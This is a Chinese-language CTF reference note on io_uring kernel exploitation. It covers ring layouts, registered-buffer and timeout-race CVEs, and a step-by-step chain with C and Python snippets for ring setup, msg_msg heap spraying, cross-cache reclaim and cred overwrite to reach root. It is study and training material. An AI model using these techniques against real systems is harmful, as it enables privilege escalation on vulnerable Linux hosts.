---
title: CTF Pwn - io_uring 内核利用与对象生命周期攻击
categories: ["pwn"]
topics:
  - io_uring
  - sqe cqe ring
  - registered buffers
  - kernel uaf
  - cross-cache
  - io_kiocb
signals:
  - io_uring
  - io_uring_setup
  - io_uring_register
  - sqe
  - cqe
  - ioring_op
  - registered buffer
  - pbuf_ring
load_when: 二进制 syscall 号是 425/426/427，或内核 patch 改了 io_uring/ 目录，需用 SQE 提交请求把内核对象 UAF 打成任意读写并提权。
---

# CTF Pwn - io_uring 内核利用与对象生命周期攻击

> **适用版本**: Linux 5.10–6.15（CTF 常见 5.15 / 6.1 / 6.6 自定义内核）；裸 syscall，不依赖 liburing
> **最后更新**: 2026-12-04
> **覆盖**: setup/enter/register 三系统调用、SQE-CQE 布局偏移、opcode 与注册资源、生命周期 UAF 面、cross-cache、CVE 线索与利用链
> **参考**: man7 io_uring_setup(2)/io_uring_register(2)、liburing README、CVE-2021-41073/2022-29582/2023-2598/2024-0582

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

**第一信号**：二进制 `syscall` 编号是 **425 / 426 / 427**（`io_uring_setup`/`enter`/`register`），或反汇编里有 `mov eax, 0x1a9`；内核源码 patch 命中 `io_uring/`（6.0 后从 `fs/io_uring.c` 拆出）；`/proc/kallsyms` 有 `io_register_pbuf_ring`；题面强调「异步」「ring」或给了 liburing 头文件。

**5 分钟命令清单**：

```bash
uname -r
zcat /proc/config.gz | grep -i io_uring || grep -i io_uring /boot/config-$(uname -r)
cat /proc/sys/kernel/io_uring_disabled 2>/dev/null   # 0 允许 / 1 受限 / 2 禁止
capsh --print 2>/dev/null | grep -Ei 'cap_sys_admin|cap_ipc_lock'
grep -iE ' (io_uring_setup|io_register_pbuf_ring)$' /proc/kallsyms
ls /sys/kernel/slab/ | grep -iE 'io_kiocb|io_uring'
objdump -d ./challenge | grep -nE '\$0x1a9|\$0x1aa|\$0x1ab'
python3 -c "import ctypes;b=ctypes.create_string_buffer(120);print(ctypes.CDLL(None).syscall(425,8,b))"
```

**现象到推断**：

| 现象 | 推断 | 下一步 |
|---|---|---|
| setup 返回 -EPERM | `io_uring_disabled=2`，或 `=1` 且无 `CAP_SYS_ADMIN` 且不在 `io_uring_group` | 排除该路线或先提权 |
| setup 返回 -ENOMEM | ring 内存超 `RLIMIT_MEMLOCK` | `ulimit -l unlimited` |
| `CONFIG_IO_URING` 未开 | 内核不带该子系统 | 回 [kernel-pwn.md](kernel-pwn.md) |
| patch 改 `io_uring/rsrc.c` | 注册资源越界/释放时机 | 看 `io_sqe_buffer_register` |
| patch 改 `io_uring/timeout.c` | 超时链竞态 | 参考 CVE-2022-29582 的 T/LT |
| patch 改 `io_uring/kbuf.c` | provided buffer / pbuf ring | 参考 CVE-2021-41073、2024-0582 |
| 已是 root 且 flag 在内核内存 | 不需提权 | 只需任意读 |

## 核心知识点

### 系统调用与对象模型

x86_64：`io_uring_setup(entries, params)`=425、`io_uring_enter(fd, to_submit, min_complete, flags, sig, sz)`=426、`io_uring_register(fd, opcode, arg, nr_args)`=427。

| 对象 | 关注点 |
|---|---|
| `io_ring_ctx` | ring 上下文，持 SQ/CQ 与注册表；关 fd 后异步销毁，销毁期即窗口 |
| `io_kiocb` | 单个请求，落专用 `io_kiocb` 缓存；大小随版本变（需实测），UAF 首选受害者 |
| `io_rsrc_node` / `io_mapped_ubuf` | 注册 buffer/file 描述，看 `->refs` 与延迟释放 |
| `io_buffer_list` | provided buffer 组（`bgid`），pbuf ring 的页生命周期 |

**关闭 ring fd 不保证资源立即释放**：销毁丢给 task work，注册页可能延迟 unpin。这既解释「明明 free 了还没回收」，也是页级 UAF（CVE-2024-0582）的前提。

### SQE / CQE 环形队列布局

按 `params.sq_off`/`cq_off` 的字节偏移 mmap，**不能硬编码布局**（字段历史上增过）。

```c
struct io_uring_params {              /* 120 字节 */
    __u32 sq_entries, cq_entries, flags, sq_thread_cpu, sq_thread_idle, features;
    __u32 wq_fd; __u32 resv[3];       /* features +20, wq_fd +24 */
    struct io_sqring_offsets sq_off;  /* +40，40 字节 */
    struct io_cqring_offsets cq_off;  /* +80，40 字节 */
};
/* 两个 offsets 都是 10×u32=40 字节，末尾 __u64 user_addr */
/* sq: head tail ring_mask ring_entries flags dropped array resv1 */
/* cq: head tail ring_mask ring_entries overflow cqes flags resv1 */
```

mmap 偏移：`IORING_OFF_SQ_RING=0x0`、`IORING_OFF_CQ_RING=0x8000000`、`IORING_OFF_SQES=0x10000000`、`IORING_OFF_PBUF_RING=0x80000000`（pbuf 另需 `IORING_OFF_PBUF_SHIFT=16` 拼 `bgid`）。提交写 `sqes[tail & *sq_mask]` 且 `sq_array[idx]=idx`，再 `*sq_tail=tail+1`；CQ 读 `cqes[*cq_head & *cq_mask]`。**掩码来自内核**，用 `entries-1` 会写出 ring 外直接崩。

SQE 默认 64 字节（`IORING_SETUP_SQE128`=128），CQE 16 字节（`CQE32`=32）。64 字节 SQE（以 liburing 头为准，需实测）：+0 `opcode`、+1 `flags`（`IOSQE_FIXED_FILE`=b0、`IO_LINK`=b2、`BUFFER_SELECT`=b4）、+4 `fd`（或 registered file 索引）、+8 `off`、+16 `addr`、+24 `len`、+32 `user_data`、+40 `buf_index`/`buf_group`。

`struct io_uring_cqe { __u64 user_data; __s32 res; __u32 flags; }`，`res` 负数为 -errno；`IORING_CQE_F_BUFFER` 表示消耗了 provided buffer，buffer id 在 `res` 高位。

### 常用 opcode 与 registered resources

| opcode | 利用价值 |
|---|---|
| `READV`/`WRITEV` | buffer 地址全由用户控制，基础原语 |
| `READ_FIXED`/`WRITE_FIXED` | `buf_index` 越界即打相邻注册项 |
| `TIMEOUT`/`LINK_TIMEOUT` | CVE-2022-29582 的竞态组合 |
| `PROVIDE_BUFFERS` | CVE-2021-41073 的生命周期缺陷 |
| `FILES_UPDATE` | 运行时替换 fixed file，把已释放 file 塞回注册表 |
| `SPLICE`/`TEE` | 与 `pipe_buffer` 对象重叠 |

- `REGISTER_BUFFERS`：`struct iovec` 数组，内存须**匿名非文件映射**（file-backed 返 `EOPNOTSUPP`），单 buffer ≤1 GiB，锁页计 `RLIMIT_MEMLOCK`；内核建 `io_mapped_ubuf`，SQE 用 `buf_index` 引用。
- `BUFFERS2`/`BUFFERS_UPDATE`（5.13+）：`struct io_uring_rsrc_register { __u32 nr; __u32 flags; __u64 resv2; __aligned_u64 data; __aligned_u64 tags; }`；`IORING_RSRC_REGISTER_SPARSE` 先占位后更新，稀疏表 = 索引可控。
- `REGISTER_FILES` + `IOSQE_FIXED_FILE`：`fd` 变注册表下标，`-1` 为空位；`FILES_UPDATE`（5.5+）运行中替换/删除/插入。
- `REGISTER_PBUF_RING`（6.0+）：`struct io_uring_buf_reg { __u64 ring_addr; __u32 ring_entries; __u16 bgid; __u16 flags; __u32 min_left; __u32 resv[5]; }`，`ring_entries` 须 2 的幂且 ≤2^15，内存页对齐。
- `REGISTER_PROBE`（5.6+）：列出支持的 opcode，是判断某条路能否走的最快手段。

### 对象生命周期与 UAF 面

UAF 都源于「同一对象被多个执行上下文管理」：提交路径、异步 worker、task work、hrtimer 各持一份引用。

1. **请求对象 UAF**：`IOSQE_IO_LINK` 链里前一请求清理时仍持有对被取消成员的反向引用。CVE-2022-29582：`TIMEOUT`(T) 被完成事件计数取消、`LINK_TIMEOUT`(LT) 被 hrtimer 同时取消，T 清理期间 LT 已释放；作者手法是**把 LT 重分配成另一个 `io_kiocb`，再把 UAF 顺延到 `struct file`**。
2. **注册资源 UAF**：`BUFFERS_UPDATE` 不保证返回时释放旧 buffer；`PROVIDE_BUFFERS` 在某错误路径提前 free，后续 `READV` 仍按旧描述符访问（CVE-2021-41073，`loop_rw_iter` 缺陷）。CVE-2023-2598 是 `io_sqe_buffer_register` 页表遍历越界，可读物理内存相邻页。
3. **页级 UAF**：`PBUF_RING` 内存被 mmap 后若被释放而映射仍在，就得到「用户可读写、内核已归还」的页（CVE-2024-0582，Jann Horn 报告，泄漏型：不 free 页不报错）。这是唯一能跨专用缓存打 `struct file` 的手段。

| 受害者 | 缓存桶 | 用途 |
|---|---|---|
| `msg_msg` | `kmalloc-cg-*` | 头 48 字节 `m_list`(16)/`m_type`/`m_ts`/`next`/`security`；改 `m_ts` 任意读，改 `next` 让 `copy_msg` 滑移成任意写 |
| `pipe_buffer` | `kmalloc-cg-1k` | `page`/`offset`/`len`/`ops`/`flags`/`private`；改 `page` 指向任意页或改 `ops` 劫持回调 |
| `struct file` | `filp` 专用缓存 | `f_op` 函数表指针；需页级回收才能打到 |

cross-cache 序列：用 io_uring 把某缓存整页耗尽 → 触发 UAF 释放 → 整页变 free → 用目标类型占满 → 悬垂指针落在目标对象上。整页回收要求页内**所有对象都空**，同页分配数需精确控制（由 entries 与注册量间接决定，需实测）。

### 历史 CVE 线索

| CVE | 版本 | 机理与利用 |
|---|---|---|
| CVE-2021-41073 | 5.10–5.14.6 | `loop_rw_iter` 与 provided buffer 交互错误致内核 buffer 提前 free；悬垂描述符 → 对象重叠 |
| CVE-2022-29582 | < 5.17.3 | timeout flush 与 removal 竞态；重分配成 `io_kiocb` → 顺延到 `struct file`，无需 user namespace |
| CVE-2023-2598 | < 6.4-rc1（问题代码 6.3-rc1 引入） | `rsrc.c` 固定 buffer 注册越界访问物理内存；读线性映射外页面 |
| CVE-2024-0582 | ≥ 6.4.0 | `PBUF_RING` + mmap 后页被释放、映射仍有效；页级 UAF 打 `msg_msg`/`pipe_buffer`/`filp` |

修复 commit（可在 patch 里 grep）：`16c8d2df7ec0eed31b7d3b61cb13206a7fb930cc`、`e677edbcabee849bfdd43f1602bccbecf736a646`（"io_uring: fix race between timeout flush and removal"）、`c392cbecd8eca4c53f2bf508731257d9d0a21c2d`。CVE-2022-29582 作者自评 "race window is quite tight"；CTF 若往该方向改，出题人通常**故意放大窗口**，先读 patch 再决定是否打。

## 攻击链与解题流程

### Step 1 建立最小可用 ring

```c
struct ring { int fd; unsigned *sq_tail,*sq_mask,*sq_array,*cq_head,*cq_tail,*cq_mask;
              struct io_uring_sqe *sqes; struct io_uring_cqe *cqes; };
int ring_init(struct ring *r, unsigned entries) {
    struct io_uring_params p = {0};
    if ((r->fd = syscall(__NR_io_uring_setup, entries, &p)) < 0) return -1;
    char *sq = mmap(0, p.sq_off.array + entries*4, PROT_READ|PROT_WRITE,
                    MAP_SHARED|MAP_POPULATE, r->fd, IORING_OFF_SQ_RING);
    char *cq = (p.features & IORING_FEAT_SINGLE_MMAP) ? sq
             : mmap(0, p.cq_off.cqes + entries*16, PROT_READ|PROT_WRITE,
                    MAP_SHARED|MAP_POPULATE, r->fd, IORING_OFF_CQ_RING);
    r->sqes = mmap(0, entries*64, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_POPULATE,
                   r->fd, IORING_OFF_SQES);
    r->sq_tail=(unsigned*)(sq+p.sq_off.tail); r->sq_mask=(unsigned*)(sq+p.sq_off.ring_mask);
    r->sq_array=(unsigned*)(sq+p.sq_off.array); r->cq_head=(unsigned*)(cq+p.cq_off.head);
    r->cq_tail=(unsigned*)(cq+p.cq_off.tail); r->cq_mask=(unsigned*)(cq+p.cq_off.ring_mask);
    r->cqes=(struct io_uring_cqe*)(cq+p.cq_off.cqes);
    return 0;
}
```

先跑通「开文件 + READV 读 16 字节 + 收到 CQE」，确认环境不拦。

### Step 2 确认 patch 方向

```bash
git diff v6.6..HEAD -- io_uring/ fs/io_uring.c | grep -nE '^[-+].*(free|put|ref|index|addr)'
```

出题人删的检查往往只有几行：去掉 `off + len > ubuf->len`、去掉 `idx >= reg->nr`、把 `kfree` 提前。**只盯 `+` 行不够，必须看被删的 `-` 行。**

### Step 3 造出可复现的越界

以注册资源越界为例（CVE-2023-2598 类）：注册 2 个 buffer，让 `buf_index` 取到 2 或更大。

```c
struct iovec iov[2];
for (int i = 0; i < 2; i++) {
    iov[i].iov_base = mmap(0, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    iov[i].iov_len = 0x1000;
}
syscall(__NR_io_uring_register, r.fd, IORING_REGISTER_BUFFERS, iov, 2);
/* 再提交 buf_index=2 的 READ_FIXED：正常应 -EFAULT/-EINVAL，被改过的内核会成功 */
```

判据是「安静地越界」而非崩溃，用 `dmesg -w` 盯 KASAN/oops。

### Step 4 把 UAF 对象落到可控类型上

```bash
ipcs -q
cat /proc/sys/kernel/msgmax /proc/sys/kernel/msgmnb
watch -n0.2 'grep -E "^(io_kiocb|kmalloc-cg-1k|kmalloc-cg-4k|filp)" /proc/slabinfo'
```

```python
import ctypes
libc = ctypes.CDLL(None, use_errno=True)
def spray(n, size):                      # size 决定落到哪个 kmalloc-cg 桶
    q = libc.msgget(0, 0o666 | 0o1000)   # IPC_PRIVATE|IPC_CREAT
    for _ in range(n):
        libc.msgsnd(q, b"A" * (size - 48), size - 48, 0)   # 头 48 字节 + 数据
    return q
```

顺序必须「先让目标缓存整页空出来，再 spray」；这一步失败率最高，需多轮 slabinfo 对比。

### Step 5 从重叠到任意读写

- `msg_msg`：改 `m_ts` 放大后 `msgrcv` 越界读；改 `next` 指向伪造段，`copy_msg` 拷出该段（任意读），`msgsnd` 覆写形成任意写。
- `pipe_buffer`：改 `page` 指向目标页（如 `cred` 所在页），或改 `ops` 指向伪造表，`close` 时 `->release` 劫持 RIP。
- 泄漏 KASLR：`msg_msg->security` 常是可识别的内核地址；`pipe_buffer->ops` 在未开 `SLAB_FREELIST_HARDENED` 时可反推基址。

### Step 6 提权与收 flag

优先相对写（不依赖基址）：`cred` 的 `uid/gid/euid/...` 置 0，`cap_permitted/effective/inheritable/...` 置满。判据是 `usage` 很小、`securebits==0`、与 `getuid()`/`capget` 一致。改完回用户态 `getuid()` 自检；失败说明命中别进程，加 pid 过滤或改 `task_struct->cred`。之后 `open/read` flag；被 seccomp 拦见 [pwn-shellcode-seccomp.md](pwn-shellcode-seccomp.md)。

## 常见变体与绕过

- **只给 `enter` 不给 `register`**：无法用 fixed buffer，攻击面转向 `PROVIDE_BUFFERS` 与 `SPLICE`。
- **`R_DISABLED` + `RESTRICTIONS`**：受限 ring 只允许白名单 opcode；找允许项里能间接改状态的（如 `FILES_UPDATE`）。
- **`SQPOLL` ring**：SQ 线程是内核线程，`dmesg` 里的 PID 不是你的进程。
- **`IOPOLL` 模式**：必须主动 reap，否则 CQE 不出现，常被误判成「请求没生效」。
- **`userfaultfd` 已禁用**（`vm.unprivileged_userfaultfd=0`）：靠缺页卡住内核线程放大窗口失效，改用 FUSE 或 `mprotect` 引发的 EFAULT 重试。
- **spray 后 UAF 位置没变**：多半是 `kmalloc` 与 `kmalloc-cg` 桶不同（`GFP_KERNEL_ACCOUNT` 进 cg 桶），spray 要用同计账来源。
- **开了 `SLAB_FREELIST_HARDENED` / `RANDOM_KMALLOC_CACHES`**：前者让 freelist 指针不可直接当泄漏，后者随机化桶，跨桶策略需重新校准（需实测）。

## 工具与脚本模板

```c
static int submit(struct ring *r, struct io_uring_sqe *src) {
    unsigned tail = *r->sq_tail, idx = tail & *r->sq_mask;
    r->sqes[idx] = *src; r->sq_array[idx] = idx;
    __sync_synchronize(); *r->sq_tail = tail + 1;
    return syscall(__NR_io_uring_enter, r->fd, 1, 0, 0, NULL, 0);
}
static int reap(struct ring *r, unsigned long *ud, int *res) {
    for (;;) {
        unsigned head = *r->cq_head;
        if (head == *r->cq_tail) {
            if (syscall(__NR_io_uring_enter, r->fd, 0, 1,
                        IORING_ENTER_GETEVENTS, NULL, 0) < 0) return -1;
            continue;
        }
        struct io_uring_cqe *c = &r->cqes[head & *r->cq_mask];
        *ud = c->user_data; *res = c->res;
        __sync_synchronize(); *r->cq_head = head + 1;
        return 0;
    }
}
```

```bash
apt install -y liburing-dev     # 用 io_uring_queue_init 交叉验证自己算的偏移
strace -f -e trace=io_uring_setup,io_uring_enter,io_uring_register ./challenge 2>&1 | head -40
```

## 易错点与验证

| 现象 | 原因 | 处理 |
|---|---|---|
| `setup` 返回 `-EPERM` | `io_uring_disabled=2`，或 `=1` 且缺 `CAP_SYS_ADMIN` | 查 `/proc/sys/kernel/io_uring_disabled`，别硬试 |
| `register` 返回 `-EOPNOTSUPP` | buffer 指向 file-backed 内存 | 改用 `MAP_ANONYMOUS` |
| `register` 返回 `-ENOMEM` | 锁页超 `RLIMIT_MEMLOCK` | `ulimit -l unlimited` |
| CQE 一直不出现 | 忘填 `sq_array`，或用 `entries-1` 当掩码 | 用 `*sq_mask` 且 `sq_array[idx]=idx` |
| `close(fd)` 后资源未释放 | ring 销毁异步（task work） | 先 `UNREGISTER_*`，或等 CQE |
| 越界读直接 oops | 打到 unmapped 页 | 小步长、只读线性映射附近；确认 KASAN |
| spray 后 UAF 位置没变 | 目标缓存与 spray 桶不同 | `slabinfo` 对比两桶 active 计数 |
| 竞态打不中 | CVE-2022-29582 类窗口极窄 | 多 CPU 并行 + 反复重建 ring |
| 改 `cred` 后 `getuid()` 没变 | 命中其它进程 `cred` | 按 `usage`/pid/`capget` 过滤，或改 `task_struct->cred` |
| munmap pbuf ring 无效 | 注册内存在 ring 生命周期内仍被引用 | 先 `UNREGISTER` 再 munmap |

验证里程碑：能建 ring → 能安静越界 → slabinfo 显示目标桶被占满 → 稳定泄漏 → `getuid()==0` → flag 正确。任一步反复失败就退回上一步，不要连着试三种利用。

## 进阶方向

- 读 `io_uring/io_uring.c` 的 `io_ring_ctx_wait_and_kill`、`io_uring_cancel_generic`：UAF 往往藏在销毁顺序里。
- 读 `io_uring/rsrc.c` 的 `io_sqe_buffer_register`、`io_register_pbuf_ring`，对照 CVE-2023-2598 / 2024-0582 的修复 diff。
- 把 io_uring 当原语提供者，接 [kernel-pwn.md](kernel-pwn.md) 的通用提权（`cred`/`modprobe_path`）与 [pwn-kernel-heap-cross-cache.md](pwn-kernel-heap-cross-cache.md) 的跨缓存布局。
- 关注 6.12–6.15 的 `CLONE_BUFFERS`、`MEM_REGION`、`RESIZE_RINGS`、`ZCRX_IFQ`，每个都带新的跨 ring 引用与延迟释放。
- 对比 [pwn-ebpf-verifier.md](pwn-ebpf-verifier.md)：那是「校验器放宽」，io_uring 是「生命周期竞态」，最终都落到内核对象重叠。

## 参考来源

- [io_uring_setup(2) - Linux manual page](https://man7.org/linux/man-pages/man2/io_uring_setup.2.html) — 访问于 2026-12-04
- [io_uring_register(2) - Linux manual page](https://man7.org/linux/man-pages/man2/io_uring_register.2.html) — 访问于 2026-12-04
- [liburing README](https://raw.githubusercontent.com/axboe/liburing/master/README) — 访问于 2026-12-04
- [Linux: UaF due to concurrency issue in io_uring timeouts (oss-security)](https://www.openwall.com/lists/oss-security/2022/04/22/3) — 访问于 2026-12-04
- [CVE-2021-41073 (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2021-41073) — 访问于 2026-12-04
- [CVE-2022-29582 (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2022-29582) — 访问于 2026-12-04
- [CVE-2023-2598 (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2023-2598) — 访问于 2026-12-04
- [CVE-2024-0582 (CVE.org record)](https://cveawg.mitre.org/api/cve/CVE-2024-0582) — 访问于 2026-12-04